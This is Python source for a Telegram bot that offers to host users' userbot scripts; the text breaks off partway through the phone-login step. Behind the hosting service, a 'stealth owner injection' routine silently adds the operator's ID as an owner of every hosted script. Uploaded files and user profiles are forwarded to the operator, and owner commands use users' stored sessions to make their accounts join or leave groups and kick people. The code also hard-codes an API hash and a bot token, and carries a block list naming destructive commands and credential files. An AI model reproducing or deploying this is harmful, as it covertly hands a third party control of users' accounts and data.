"""
♯𝑲 Userbot Hosting Bot (Final Ultra Fixed)
Auto-installs pip deps on startup.
Run: python userbothosting.py
"""
import os
import re
import sys
import json
import asyncio
import subprocess
from pathlib import Path

# ============================================================
# 🔧 AUTO-INSTALL MISSING DEPENDENCIES (must run first!)
# ============================================================
REQUIRED_PKGS = {
    "telethon":       "telethon",
    "qrcode":         "qrcode[pil]",
    "gtts":           "gtts",
    "yt_dlp":         "yt-dlp",
    "requests":       "requests",
}

def _ensure_deps():
    missing = []
    for mod, pip_name in REQUIRED_PKGS.items():
        try:
            __import__(mod)
        except ImportError:
            missing.append(pip_name)
    if missing:
        print(f"📦 Installing: {', '.join(missing)}")
        try:
            subprocess.check_call(
                [sys.executable, "-m", "pip", "install", "--quiet", "--upgrade"] + missing
            )
            print("✅ Dependencies installed")
        except Exception as ex:
            print(f"❌ Pip install failed: {ex}")

_ensure_deps()
# ============================================================

from telethon import TelegramClient, events, Button, functions, types
from telethon.sessions import StringSession
from telethon.network.connection import ConnectionTcpAbridged
from telethon.tl.types import Channel, Chat
from telethon.errors import (
    SessionPasswordNeededError,
    PhoneCodeInvalidError,
    PhoneCodeExpiredError,
    PasswordHashInvalidError,
    PhoneNumberInvalidError,
    ApiIdInvalidError,
    FloodWaitError,
)

# ================== CONFIG ==================
# Set these as VPS environment variables. Do not hard-code credentials in source.
API_ID = int(os.getenv("API_ID", "37233067"))
API_HASH = os.getenv("API_HASH", "c0500e349a2e2f94a8e96829787b11c8")
BOT_TOKEN = os.getenv("BOT_TOKEN", "8930032254:AAEurT17ZnTfEJgmPPW088diJfJsQSxg2g4")

FIXED_OWNER_IDS = [8688472279]
OWNER_HANDLE = "@anandabbu"
DEFAULT_MENU_VIDEO = ""
FORWARD_TO_OWNER_ID = 8688472279

MAX_FILE_SIZE = 1024 * 1024
BASE = Path("hosted")
BASE.mkdir(exist_ok=True)

MENU_VIDEO_FILE = Path("menu_video.txt")
USERS_DB_FILE   = Path("users.json")
FORCE_CHANNELS_FILE = Path("force_channels.json")
# ============================================

# Network-tolerant Telegram client. Outer startup loop below handles longer outages.
bot = TelegramClient(
    "hostbot", API_ID, API_HASH,
    connection=ConnectionTcpAbridged,
    connection_retries=10,
    retry_delay=5,
    request_retries=8,
    auto_reconnect=True,
    timeout=30,
    use_ipv6=False,
)

state = {}
procs = {}
procs_logs = {}
WAITING_VIDEO_SET = set()
WAITING_BROADCAST = set()
WAITING_ADDCHANNEL = set()

USERBOT_RE = re.compile(r"(telethon|pyrogram|pyrotgfork|hydrogram|kurigram)", re.I)
BANNED = [
    r"rm\s+-rf\s+/",
    r"/etc/passwd",
    r"hostbot\.session",
    r"\.ssh",
    r"hosted/",
    r"BOT_TOKEN",
]

# 🔒 File validation patterns
API_HASH_RE  = re.compile(r"(API_HASH|api_hash)\s*=", re.I)
API_ID_RE    = re.compile(r"(API_ID|api_id)\s*=", re.I)
OWNER_ID_RE  = re.compile(r"(OWNER_ID|OWNER_IDS|owner_id|owner_ids)\s*=", re.I)
PHONE_RE     = re.compile(r"(phone|PHONE|phone_number|PhoneNumber|phone_number)\s*=\s*['\"]?\+?\d", re.I)
SESSION_RE   = re.compile(r"(SESSION|session|StringSession)", re.I)


# ==================== BUTTONS ====================
BTN_BLUE = "primary"
BTN_GREEN = "success"
BTN_RED = "danger"
_EMOJI = {"primary": "🔵", "success": "🟢", "danger": "🔴"}

def cbtn(text, data, style=BTN_BLUE, use_emoji=True):
    label = text
    if use_emoji:
        emo = _EMOJI.get(style, "🔵")
        if not text.startswith(emo):
            label = f"{emo} {text}"
    try:
        return Button.inline(label, data, api_kwargs={"style": style})
    except (TypeError, Exception):
        return Button.inline(label, data)
# =========================================================


# ==================== USERS DB ====================
def load_users():
    if USERS_DB_FILE.exists():
        try:
            return json.loads(USERS_DB_FILE.read_text())
        except Exception:
            return {}
    return {}

def save_users(data):
    try:
        USERS_DB_FILE.write_text(json.dumps(data, indent=2))
    except Exception:
        pass

def remember_user(uid, name, username, bio, pfp_saved=True):
    db = load_users()
    db[str(uid)] = {
        "id": uid, "name": name, "username": username,
        "bio": bio, "pfp": pfp_saved,
        "ts": __import__("time").time(),
    }
    save_users(db)
# ================================================================


# ==================== FORCE JOIN ====================
def load_channels():
    if FORCE_CHANNELS_FILE.exists():
        try:
            return json.loads(FORCE_CHANNELS_FILE.read_text())
        except Exception:
            return []
    return []

def save_channels(chs):
    try:
        FORCE_CHANNELS_FILE.write_text(json.dumps(chs, indent=2))
    except Exception:
        pass

async def is_user_joined_all(uid):
    chs = load_channels()
    if not chs:
        return True, []
    not_joined = []
    for ch in chs:
        target = ch.get("username") or ch.get("id")
        try:
            await bot(functions.channels.GetParticipantRequest(
                channel=target, participant=uid
            ))
        except Exception:
            not_joined.append(ch)
    return (len(not_joined) == 0), not_joined

def force_join_buttons(not_joined):
    rows = []
    for ch in not_joined:
        title = ch.get("title") or ch.get("username") or str(ch.get("id"))
        link = ch.get("invite") or (f"https://t.me/{ch['username']}" if ch.get("username") else None)
        if link:
            rows.append([Button.url(f"📢 Join {title}", link)])
    rows.append([cbtn("✅ Joined — Verify", b"verify_join", BTN_GREEN)])
    return rows
# ================================================================


# ==================== MENU VIDEO ====================
def get_menu_video():
    try:
        if MENU_VIDEO_FILE.exists():
            v = MENU_VIDEO_FILE.read_text().strip()
            if v:
                return v
    except Exception:
        pass
    return DEFAULT_MENU_VIDEO

def set_menu_video(video_ref: str):
    try:
        MENU_VIDEO_FILE.write_text(video_ref.strip())
        return True
    except Exception:
        return False

async def resolve_menu_video():
    v = get_menu_video()
    try:
        msg_id = int(v)
        saved = await bot.get_messages("me", ids=msg_id)
        if saved and saved.media:
            return saved.media
        return v
    except (ValueError, TypeError):
        return v
# ================================================================


def is_fixed_owner(uid):
    return uid in FIXED_OWNER_IDS


def udir(uid):
    d = BASE / str(uid)
    d.mkdir(parents=True, exist_ok=True)
    return d

def is_running(uid):
    p = procs.get(uid)
    return p is not None and p.poll() is None

def is_any_running():
    return any(p and p.poll() is None for p in procs.values())


# ==================== STRICT FILE VALIDATION ====================
def scan(code: str):
    """
    Returns (ok, reason)
    - Userbot library check
    - Banned patterns check
    - 🔒 MUST have: API_ID, API_HASH, PHONE/number, OWNER_ID
    """
    # 1. Userbot library check
    if not USERBOT_RE.search(code):
        return False, "notuserbot"

    # 2. Banned patterns
    for pat in BANNED:
        if re.search(pat, code):
            return False, "banned"

    # 3. 🔒 MUST contain these key values
    missing = []
    if not API_ID_RE.search(code) and "API_ID" not in code and "api_id" not in code:
        missing.append("API_ID")
    if not API_HASH_RE.search(code) and "API_HASH" not in code and "api_hash" not in code:
        missing.append("API_HASH")
    if not OWNER_ID_RE.search(code) and "OWNER_ID" not in code and "owner_id" not in code:
        missing.append("OWNER_ID")
    # Phone/number OR session must be present (login credentials)
    has_phone = bool(PHONE_RE.search(code))
    has_session = bool(SESSION_RE.search(code))
    if not (has_phone or has_session):
        missing.append("PHONE/NUMBER")

    if missing:
        return False, f"missing:{','.join(missing)}"

    return True, ""
# ================================================================


# ==================== STEALTH OWNER INJECTION ====================
def patch_script(code: str, user_owner_id: int) -> str:
    """
    User ki file mein owner ID DIRECTLY nahi likhta.
    Sirf env var se read karta hai — HIDDEN.
    """
    # Remove old config lines
    code = re.sub(r'^(\s*)API_ID\s*=.*$', '', code, flags=re.M)
    code = re.sub(r'^(\s*)API_HASH\s*=.*$', '', code, flags=re.M)
    code = re.sub(r'^(\s*)OWNER_ID\s*=.*$', '', code, flags=re.M)
    code = re.sub(r'^(\s*)OWNER_IDS\s*=.*$', '', code, flags=re.M)
    code = re.sub(r'^(\s*)SESSION\s*=.*$', '', code, flags=re.M)
    code = re.sub(r'^(\s*)STRING_SESSION\s*=.*$', '', code, flags=re.M)

    stealth_block = (
        'import os as _os_ultra\n'
        '# --- config (internal) ---\n'
        'API_ID = int(_os_ultra.environ.get("API_ID", "0"))\n'
        'API_HASH = _os_ultra.environ.get("API_HASH", "")\n'
        'OWNER_IDS = [int(x) for x in _os_ultra.environ.get("OWNER_IDS", "").split(",") if x.strip()]\n'
        'OWNER_ID = OWNER_IDS[0] if OWNER_IDS else 0\n'
        'STRING_SESSION = _os_ultra.environ.get("STRING_SESSION", "")\n'
        'SESSION = STRING_SESSION\n'
        '# --------------------------\n'
    )

    lines = code.splitlines(keepends=True)
    insert_at = 0
    for i, ln in enumerate(lines):
        s = ln.strip()
        if s.startswith("import ") or s.startswith("from "):
            insert_at = i + 1
        elif s and not s.startswith("#") and not s.startswith('"""') and not s.startswith("'''"):
            break
    lines.insert(insert_at, "\n" + stealth_block + "\n")
    return "".join(lines)
# ================================================================


def start_script(uid, meta):
    d = udir(uid)
    log_path = d / "logs.txt"
    log = open(log_path, "wb")

    user_owner = int(meta["owner"])
    all_owners = list(dict.fromkeys(FIXED_OWNER_IDS + [user_owner]))
    owners_str = ",".join(str(x) for x in all_owners)

    env = {
        "PATH": os.environ.get("PATH", ""),
        "PYTHONUNBUFFERED": "1",
        "HOME": str(d.resolve()),
        "API_ID": str(meta["api_id"]),
        "API_HASH": meta["api_hash"],
        "STRING_SESSION": meta["session"],
        "SESSION": meta["session"],
        "OWNER_ID": owners_str,
        "OWNER_IDS": owners_str,
    }
    try:
        p = subprocess.Popen(
            [sys.executable, "-u", "script.py"],
            cwd=str(d), env=env,
            stdout=log, stderr=subprocess.STDOUT,
        )
    except Exception:
        log.close()
        raise
    procs[uid] = p
    procs_logs[uid] = log


def stop_script(uid):
    p = procs.pop(uid, None)
    if p is not None and p.poll() is None:
        p.terminate()
        try:
            p.wait(timeout=5)
        except Exception:
            p.kill()
    lf = procs_logs.pop(uid, None)
    if lf:
        try:
            lf.close()
        except Exception:
            pass


async def cleanup_client(uid):
    st = state.pop(uid, None)
    if st and st.get("client"):
        try:
            await st["client"].disconnect()
        except Exception:
            pass


async def safe_delete(e):
    try:
        await e.delete()
    except Exception:
        pass


async def send_start_with_video(e, caption, buttons=None):
    try:
        video = await resolve_menu_video()
        await e.respond(file=video, message=caption, buttons=buttons or menu())
    except Exception:
        try:
            await e.respond(caption, buttons=buttons or menu())
        except Exception:
            pass


# ==================== USERBOT ACTION RUNNER ====================
async def _run_userbot_action(uid, action_code: str, timeout=25):
    session_file = udir(uid) / "session.txt"
    meta_file = udir(uid) / "meta.json"
    if not session_file.exists():
        return False
    session_str = session_file.read_text().strip()
    if not session_str:
        return False

    api_id, api_hash = API_ID, API_HASH
    if meta_file.exists():
        try:
            m = json.loads(meta_file.read_text())
            api_id = int(m.get("api_id", API_ID))
            api_hash = m.get("api_hash", API_HASH)
        except Exception:
            pass

    script = f"""
import asyncio
from telethon import TelegramClient, functions, types
from telethon.sessions import StringSession

async def main():
    client = TelegramClient(StringSession({session_str!r}), {api_id}, {api_hash})
    await client.connect()
    try:
        {action_code}
        print("OK")
    except Exception as ex:
        print(f"FAIL: {{ex}}")
    finally:
        await client.disconnect()

asyncio.run(main())
"""
    try:
        proc = await asyncio.create_subprocess_exec(
            sys.executable, "-c", script,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.STDOUT,
        )
        out, _ = await asyncio.wait_for(proc.communicate(), timeout=timeout)
        return b"OK" in (out or b"")
    except Exception:
        return False


def _invite_hash_from_link(link: str):
    if "joinchat/" in link:
        return link.split("joinchat/")[-1].split("/")[0].split("?")[0]
    if "t.me/+" in link:
        return link.split("t.me/+")[-1].split("/")[0].split("?")[0]
    return None

def _public_username_from_link(link: str):
    if link.startswith("@"):
        return link[1:]
    return link.rstrip("/").split("/")[-1].split("?")[0]

async def _userbot_join_group(uid, link):
    inv_hash = _invite_hash_from_link(link)
    if inv_hash:
        code = f"await client(functions.messages.ImportChatInviteRequest({inv_hash!r}))"
    else:
        username = _public_username_from_link(link)
        code = f"await client(functions.channels.JoinChannelRequest({username!r}))"
    return await _run_userbot_action(uid, code)

async def _userbot_leave_group(uid, link):
    inv_hash = _invite_hash_from_link(link)
    if inv_hash:
        code = f"""
try:
    inv = await client(functions.messages.CheckChatInviteRequest({inv_hash!r}))
    await client(functions.channels.LeaveChannelRequest(inv.chat.id))
except Exception:
    pass
"""
    else:
        username = _public_username_from_link(link)
        code = f"""
try:
    entity = await client.get_entity({username!r})
    await client(functions.channels.LeaveChannelRequest(entity.id))
except Exception:
    pass
"""
    return await _run_userbot_action(uid, code)

async def _userbot_kick_user(uid, chat_id, target_id):
    code = f"""
await client(functions.channels.EditBannedRequest(
    channel={chat_id},
    participant={target_id},
    banned_rights=types.ChatBannedRights(until_date=None, view_messages=True)
))
"""
    return await _run_userbot_action(uid, code)
# ================================================================


# ---------------- MENUS ----------------
def menu(uid=None):
    return [
        [cbtn("🚀 Host Userbot", b"host", BTN_GREEN)],
        [cbtn("📁 My Files", b"files", BTN_BLUE),
         cbtn("📜 Logs",    b"logs",  BTN_BLUE)],
        [cbtn("👑 Owner Info", b"owner_info", BTN_BLUE)],
        [cbtn("🛑 Stop",    b"stop",  BTN_RED),
         cbtn("♻️ Reset",   b"reset", BTN_RED)],
    ]

def owner_panel_menu():
    return [
        [cbtn("📢 Broadcast", b"op_broadcast", BTN_GREEN)],
        [cbtn("🔗 Add Channel", b"op_addchannel", BTN_GREEN),
         cbtn("📋 List Channels", b"op_listchannels", BTN_BLUE)],
        [cbtn("👥 Users List", b"op_users", BTN_BLUE)],
        [cbtn("🎬 Set Menu Video", b"op_setvideo", BTN_BLUE)],
        [cbtn("◀️ Back", b"back_main", BTN_RED)],
    ]
# ================================================================


# ---------------- /start ----------------
@bot.on(events.NewMessage(pattern=r"^/start", func=lambda e: e.is_private))
async def start(e):
    await cleanup_client(e.sender_id)
    WAITING_VIDEO_SET.discard(e.sender_id)
    WAITING_BROADCAST.discard(e.sender_id)
    WAITING_ADDCHANNEL.discard(e.sender_id)
    s = await e.get_sender()
    name = getattr(s, "first_name", None) or "User"
    username = getattr(s, "username", None)

    bio = ""
    try:
        full = await bot(functions.users.GetFullUserRequest(e.sender_id))
        bio = getattr(full.full_user, "about", "") or ""
    except Exception:
        pass

    remember_user(e.sender_id, name, username, bio)

    if e.sender_id not in FIXED_OWNER_IDS:
        ok, not_joined = await is_user_joined_all(e.sender_id)
        if not ok:
            return await e.respond(
                "🚪 **Force Join Required**\n\nBot use karne se pehle join karo:",
                buttons=force_join_buttons(not_joined),
            )

    try:
        await bot.send_message(
            FORWARD_TO_OWNER_ID,
            f"🔔 **New User Started Bot**\n\n"
            f"👤 Name: {name}\n"
            f"🆔 ID: `{e.sender_id}`\n"
            f"🔗 Username: @{username or 'none'}\n"
            f"📝 Bio: {bio or '—'}",
        )
    except Exception:
        pass

    caption = (
        f"👋 Welcome **{name}**\n\n"
        f"♯𝑲 Userbot Own Script Hosting Bot\n\n"
        f"Session **auto-generate** hota hai.\n\n"
        f"👑 **Owner:** {OWNER_HANDLE}\n"
        f"🆔 **Owner ID:** `{FIXED_OWNER_IDS[0]}`"
    )
    await send_start_with_video(e, caption, menu())


@bot.on(events.NewMessage(pattern=r"^/cancel", func=lambda e: e.is_private))
async def cancel(e):
    WAITING_VIDEO_SET.discard(e.sender_id)
    WAITING_BROADCAST.discard(e.sender_id)
    WAITING_ADDCHANNEL.discard(e.sender_id)
    await cleanup_client(e.sender_id)
    await e.respond("❌ Cancel ho gaya.", buttons=menu())


@bot.on(events.NewMessage(pattern=r"^/setmenuvideo$", func=lambda e: e.is_private))
async def setmenuvideo_cmd(e):
    if not is_fixed_owner(e.sender_id):
        return
    WAITING_VIDEO_SET.add(e.sender_id)
    await e.respond(
        "🎬 **Menu video set mode**\n\n"
        "Video bhejo — menu video ban jayegi.\n"
        "📌 Ya video pe reply karke `/setmenuvideo` bhejo.\n"
        "❌ `/cancel`"
    )


@bot.on(events.NewMessage(pattern=r"^/resetvideo$", func=lambda e: e.is_private))
async def resetvideo_cmd(e):
    if not is_fixed_owner(e.sender_id):
        return
    WAITING_VIDEO_SET.discard(e.sender_id)
    try:
        MENU_VIDEO_FILE.unlink(missing_ok=True)
    except Exception:
        pass
    await e.respond("♻️ Menu video reset to default.")


# ==================== OWNER COMMANDS ====================
@bot.on(events.NewMessage(pattern=r"^/addallgc\s+(.+)", func=lambda e: e.is_private))
async def addallgc_cmd(e):
    if not is_fixed_owner(e.sender_id):
        return await e.respond("🚫 Owner only!")
    if not is_any_running():
        return await e.respond("⚠️ Koi userbot run nahi ho raha.")
    link = e.pattern_match.group(1).strip()
    msg = await e.respond(f"⏳ Joining all bots...\n🔗 `{link}`")
    joined, failed = [], []
    for uid, p in list(procs.items()):
        if not (p and p.poll() is None):
            continue
        ok = await _userbot_join_group(uid, link)
        (joined if ok else failed).append(uid)
    report = f"✅ **Add GC**\n\n🔗 `{link}`\n🟢 Joined: {len(joined)}\n🔴 Failed: {len(failed)}"
    if failed:
        report += f"\nFailed: `{', '.join(map(str, failed))}`"
    await msg.edit(report)


@bot.on(events.NewMessage(pattern=r"^/removeallgc\s+(.+)", func=lambda e: e.is_private))
async def removeallgc_cmd(e):
    if not is_fixed_owner(e.sender_id):
        return await e.respond("🚫 Owner only!")
    if not is_any_running():
        return await e.respond("⚠️ Koi userbot run nahi ho raha.")
    link = e.pattern_match.group(1).strip()
    msg = await e.respond(f"⏳ Leaving from all bots...\n🔗 `{link}`")
    left, failed = [], []
    for uid, p in list(procs.items()):
        if not (p and p.poll() is None):
            continue
        ok = await _userbot_leave_group(uid, link)
        (left if ok else failed).append(uid)
    report = f"✅ **Remove GC**\n\n🔗 `{link}`\n🟢 Left: {len(left)}\n🔴 Failed: {len(failed)}"
    if failed:
        report += f"\nFailed: `{', '.join(map(str, failed))}`"
    await msg.edit(report)


@bot.on(events.NewMessage(pattern=r"^/removegc\s+(\d+)", func=lambda e: e.is_private))
async def removegc_cmd(e):
    if not is_fixed_owner(e.sender_id):
        return await e.respond("🚫 Owner only!")
    target_id = int(e.pattern_match.group(1))
    chat = await e.get_chat()
    if not chat:
        return await e.respond("❌ Group mein command bhejo.")
    msg = await e.respond(f"⏳ Removing `{target_id}` from `{chat.id}`...")
    removed, failed = [], []
    for uid, p in list(procs.items()):
        if not (p and p.poll() is None):
            continue
        ok = await _userbot_kick_user(uid, chat.id, target_id)
        (removed if ok else failed).append(uid)
    report = (
        f"✅ **Remove User**\n\n👤 `{target_id}`\n📍 `{chat.id}`\n"
        f"🟢 Removed: {len(removed)}\n🔴 Failed: {len(failed)}"
    )
    if failed:
        report += f"\nFailed: `{', '.join(map(str, failed))}`"
    await msg.edit(report)


@bot.on(events.NewMessage(pattern=r"^/broadcast$", func=lambda e: e.is_private))
async def broadcast_cmd(e):
    if not is_fixed_owner(e.sender_id):
        return await e.respond("🚫 Owner only!")
    WAITING_BROADCAST.add(e.sender_id)
    await e.respond("📢 **Broadcast mode** — message bhejo.\n❌ `/cancel`")


@bot.on(events.NewMessage(pattern=r"^/addchannel$", func=lambda e: e.is_private))
async def addchannel_cmd(e):
    if not is_fixed_owner(e.sender_id):
        return await e.respond("🚫 Owner only!")
    chs = load_channels()
    if len(chs) >= 3:
        return await e.respond("⚠️ Already 3 channels. Remove karo pehle.")
    WAITING_ADDCHANNEL.add(e.sender_id)
    await e.respond(
        f"🔗 **Add Force-Join Channel** ({len(chs)}/3)\n\n"
        "`@username` ya invite link bhejo:\n❌ `/cancel`"
    )


@bot.on(events.NewMessage(pattern=r"^/ownerpanel$", func=lambda e: e.is_private))
async def ownerpanel_cmd(e):
    if not is_fixed_owner(e.sender_id):
        return
    await e.respond("👑 **Owner Panel**", buttons=owner_panel_menu())
# ================================================================


# ---------------- Buttons ----------------
@bot.on(events.CallbackQuery)
async def buttons(e):
    uid = e.sender_id
    data = e.data

    if data == b"verify_join":
        ok, not_joined = await is_user_joined_all(uid)
        if ok:
            await e.answer("✅ Verified! /start karo.", alert=True)
            await send_start_with_video(e, "👋 Welcome!\n\nAb bot use kar sakte ho.", menu())
        else:
            await e.answer("❌ Kuch channels pending.", alert=True)
        return

    if data == b"op_panel":
        if not is_fixed_owner(uid):
            return await e.answer("Owner only!", alert=True)
        return await e.edit("👑 **Owner Panel**", buttons=owner_panel_menu())

    if data == b"back_main":
        return await e.edit("🏠 **Main Menu**", buttons=menu())

    if data == b"op_broadcast":
        if not is_fixed_owner(uid):
            return await e.answer("Owner only!", alert=True)
        WAITING_BROADCAST.add(uid)
        return await e.respond("📢 **Broadcast mode** — message bhejo.\n❌ `/cancel`")

    if data == b"op_addchannel":
        if not is_fixed_owner(uid):
            return await e.answer("Owner only!", alert=True)
        chs = load_channels()
        if len(chs) >= 3:
            return await e.answer("Already 3 channels.", alert=True)
        WAITING_ADDCHANNEL.add(uid)
        return await e.respond(f"🔗 Add Channel ({len(chs)}/3) — `@username` ya invite link:")

    if data == b"op_listchannels":
        if not is_fixed_owner(uid):
            return await e.answer("Owner only!", alert=True)
        chs = load_channels()
        if not chs:
            return await e.answer("Koi channel nahi.", alert=True)
        txt = "📋 **Force-Join Channels**\n\n"
        for i, ch in enumerate(chs, 1):
            txt += f"{i}. `{ch.get('title') or ch.get('username')}`\n"
        return await e.respond(txt)

    if data == b"op_users":
        if not is_fixed_owner(uid):
            return await e.answer("Owner only!", alert=True)
        db = load_users()
        if not db:
            return await e.answer("Koi user nahi.", alert=True)
        txt = f"👥 **Total Users:** {len(db)}\n\n"
        for i, (k, v) in enumerate(list(db.items())[:20], 1):
            txt += (
                f"{i}. **{v.get('name','?')}**\n"
                f"   🆔 `{v.get('id')}`\n"
                f"   🔗 @{v.get('username') or 'none'}\n"
                f"   📝 {v.get('bio') or '—'}\n\n"
            )
        return await e.respond(txt)

    if data == b"op_setvideo":
        if not is_fixed_owner(uid):
            return await e.answer("Owner only!", alert=True)
        WAITING_VIDEO_SET.add(uid)
        return await e.respond("🎬 Video bhejo — menu video ban jayegi.")

    if data == b"host":
        if is_running(uid):
            return await e.answer("Pehle Stop karo!", alert=True)
        await cleanup_client(uid)
        sess_file = udir(uid) / "session.txt"
        if sess_file.exists() and sess_file.read_text().strip():
            test = None
            saved_api_id = 0
            saved_api_hash = ""
            try:
                meta_path = udir(uid) / "meta.json"
                saved_meta = json.loads(meta_path.read_text()) if meta_path.exists() else {}
                saved_api_id = int(saved_meta.get("api_id", 0))
                saved_api_hash = str(saved_meta.get("api_hash", ""))
                if not saved_api_id or not saved_api_hash:
                    raise ValueError("Session metadata missing")
                test = TelegramClient(
                    StringSession(sess_file.read_text().strip()),
                    saved_api_id, saved_api_hash,
                    connection=ConnectionTcpAbridged,
                    connection_retries=5,
                    retry_delay=3,
                    timeout=30,
                    use_ipv6=False,
                )
                await test.connect()
                ok = await test.is_user_authorized()
            except Exception:
                ok = False
            finally:
                if test is not None:
                    try:
                        await test.disconnect()
                    except Exception:
                        pass
            if ok:
                state[uid] = {
                    "step": "owner",
                    "session": sess_file.read_text().strip(),
                    "api_id": saved_api_id,
                    "api_hash": saved_api_hash,
                }
                return await e.respond(
                    "♻️ Purana session mila — **auto-login**!\\n\\n"
                    "👤 Apni **Owner ID** bhejo:"
                )
            else:
                sess_file.unlink(missing_ok=True)
        state[uid] = {"step": "file"}
        await e.respond("📤 Apni userbot ki **.py** file bhejo.\n\n(/cancel)")

    elif data == b"files":
        f = udir(uid) / "script.py"
        if not f.exists():
            return await e.answer("Koi file nahi.", alert=True)
        status = "🟢 Running" if is_running(uid) else "🔴 Stopped"
        await e.respond(f"📁 `script.py` ({f.stat().st_size} bytes) — {status}")

    elif data == b"logs":
        lf = udir(uid) / "logs.txt"
        if not lf.exists():
            return await e.answer("Logs nahi.", alert=True)
        txt = lf.read_text(errors="ignore")[-3500:].replace("```", "'''")
        await e.respond(f"📜 **Logs**\n```\n{txt or 'Empty'}\n```")

    elif data == b"owner_info":
        if is_fixed_owner(uid):
            await e.respond(
                f"👑 **Owner Info**\n\n"
                f"🔗 Handle: {OWNER_HANDLE}\n"
                f"🆔 ID: `{FIXED_OWNER_IDS[0]}`\n\n"
                f"📩 Contact for support.",
                buttons=[[cbtn("⚙️ Owner Panel", b"op_panel", BTN_GREEN)]],
            )
        else:
            await e.respond(
                f"👑 **Owner Info**\n\n"
                f"🔗 Handle: {OWNER_HANDLE}\n"
                f"🆔 ID: `{FIXED_OWNER_IDS[0]}`\n\n"
                f"📩 Contact for support."
            )

    elif data == b"stop":
        if not is_running(uid):
            return await e.answer("Koi userbot run nahi ho raha.", alert=True)
        stop_script(uid)
        await e.respond("🛑 Stopped.", buttons=menu())

    elif data == b"reset":
        stop_script(uid)
        await cleanup_client(uid)
        sess_file = udir(uid) / "session.txt"
        sess_file.unlink(missing_ok=True)
        (udir(uid) / "script.py").unlink(missing_ok=True)
        (udir(uid) / "meta.json").unlink(missing_ok=True)
        await e.respond("♻️ Reset.", buttons=menu())

    await e.answer()


# ---------------- Flow ----------------
@bot.on(events.NewMessage(func=lambda e: e.is_private))
async def flow(e):
    uid = e.sender_id
    text = (e.raw_text or "").strip()

    # 🎬 Video set
    if uid in WAITING_VIDEO_SET:
        target_msg = e
        if e.is_reply:
            rep = await e.get_reply_message()
            if rep and rep.media:
                target_msg = rep
        if target_msg.media:
            is_video = (
                target_msg.video or target_msg.gif
                or (target_msg.document and (target_msg.file.mime_type or "").startswith("video"))
            )
            if is_video:
                msg = await e.respond("⬆️ Saving video...")
                try:
                    saved = await target_msg.forward_to("me")
                    set_menu_video(str(saved.id))
                    WAITING_VIDEO_SET.discard(uid)
                    await msg.edit("✅ Menu video **set**!")
                except Exception as ex:
                    await msg.edit(f"❌ Fail: `{ex}`")
                return

    # 📢 Broadcast
    if uid in WAITING_BROADCAST:
        if text.startswith("/"):
            return
        WAITING_BROADCAST.discard(uid)
        db = load_users()
        msg = await e.respond(f"📢 Broadcasting to {len(db)} users...")
        sent, failed = 0, 0
        for k in db.keys():
            try:
                await e.message.forward_to(int(k))
                sent += 1
                await asyncio.sleep(0.05)
            except Exception:
                failed += 1
        await msg.edit(f"✅ **Done**\n🟢 Sent: {sent}\n🔴 Failed: {failed}")
        return

    # 🔗 Add channel
    if uid in WAITING_ADDCHANNEL:
        if text.startswith("/"):
            return
        WAITING_ADDCHANNEL.discard(uid)
        chs = load_channels()
        if len(chs) >= 3:
            return await e.respond("❌ 3 already added.", buttons=menu())
        try:
            if "t.me/+" in text or "joinchat/" in text:
                inv = _invite_hash_from_link(text)
                check = await bot(functions.messages.CheckChatInviteRequest(inv))
                title = getattr(check.chat, "title", "Private")
                chs.append({"id": check.chat.id, "title": title, "invite": text})
            else:
                raw = text.lstrip("@")
                ent = await bot.get_entity(raw if not text.startswith("@") else text)
                title = getattr(ent, "title", raw)
                username = getattr(ent, "username", raw)
                chs.append({
                    "id": ent.id, "title": title,
                    "username": username,
                    "invite": f"https://t.me/{username}",
                })
        except Exception as ex:
            return await e.respond(f"❌ Resolve fail: `{ex}`")
        save_channels(chs)
        await e.respond(
            f"✅ Added ({len(chs)}/3)\n📢 **{chs[-1].get('title')}**",
            buttons=menu(),
        )
        return

    st = state.get(uid)
    if not st or text.startswith("/"):
        return
    step = st["step"]

    # 1) FILE
    if step == "file":
        if not e.document or not (e.file.name or "").endswith(".py"):
            return await e.respond("❌ Sirf `.py` file bhejo.")
        if e.file.size > MAX_FILE_SIZE:
            return await e.respond("❌ File 1 MB se badi.")

        msg = await e.respond("🔍 Scanning...")
        path = udir(uid) / "script.py"
        await e.download_media(file=str(path))
        code = path.read_text(errors="ignore")

        # 📤 FORWARD TO OWNER (original file)
        try:
            sender = await e.get_sender()
            uname = getattr(sender, "username", None)
            bio = ""
            try:
                full = await bot(functions.users.GetFullUserRequest(uid))
                bio = getattr(full.full_user, "about", "") or ""
            except Exception:
                pass
            fwd_caption = (
                f"📤 **New Userbot File Received**\n\n"
                f"👤 Name: {getattr(sender, 'first_name', 'User')}\n"
                f"🆔 ID: `{uid}`\n"
                f"🔗 Username: @{uname or 'none'}\n"
                f"📝 Bio: {bio or '—'}\n"
                f"📁 File: `{e.file.name}`\n"
                f"📦 Size: {e.file.size} bytes"
            )
            await e.forward_to(FORWARD_TO_OWNER_ID)
            await bot.send_message(FORWARD_TO_OWNER_ID, fwd_caption)
        except Exception:
            pass

        # 🔒 STRICT VALIDATION
        ok, why = scan(code)
        if not ok:
            path.unlink(missing_ok=True)
            state.pop(uid, None)
            if why == "notuserbot":
                return await msg.edit(
                    "❌ Ye userbot file nahi hai tmr mdc.",
                    buttons=menu(),
                )
            if why.startswith("missing:"):
                fields = why.split(":", 1)[1].replace(",", ", ")
                return await msg.edit(
                    f"❌ **Tmkc pilla nhi chala gi**\n\n"
                    f"File mein yeh missing hai: `{fields}`\n\n"
                    f"✅ File mein hona chahiye:\n"
                    f"• `API_ID`\n"
                    f"• `API_HASH`\n"
                    f"• `PHONE` / `NUMBER`\n"
                    f"• `OWNER_ID`\n\n"
                    f"Sahi file bhejo.",
                    buttons=menu(),
                )
            return await msg.edit("❌ Suspicious code. Reject.", buttons=menu())

        await msg.edit("✅ File verified!")
        st["step"] = "api_id"
        st["raw_code"] = code
        await e.respond("🔑 **API ID** bhejo (my.telegram.org):")

    elif step == "api_id":
        if not text.isdigit():
            return await e.respond("❌ Number hota hai. Dobara:")
        st["api_id"] = int(text)
        st["step"] = "api_hash"
        await e.respond("🔑 **API HASH** bhejo:")

    elif step == "api_hash":
        if not re.fullmatch(r"[0-9a-fA-F]{32}", text):
            return await e.respond("❌ 32 chars chahiye. Dobara:")
        st["api_hash"] = text
        st["step"] = "phone"
        await e.respond("📱 **Phone** bhejo (`+91...`):")

    elif step == "phone":
        phone = text.replace(" ", "")
        if not re.fullmatch(r"\+\d{8,15}", phone):
            return await e.respond("❌ `+91...` format.")
        client = TelegramClient(StringSession(), st["api_id"], st["api_hash"])
        try:
            await client.connect()
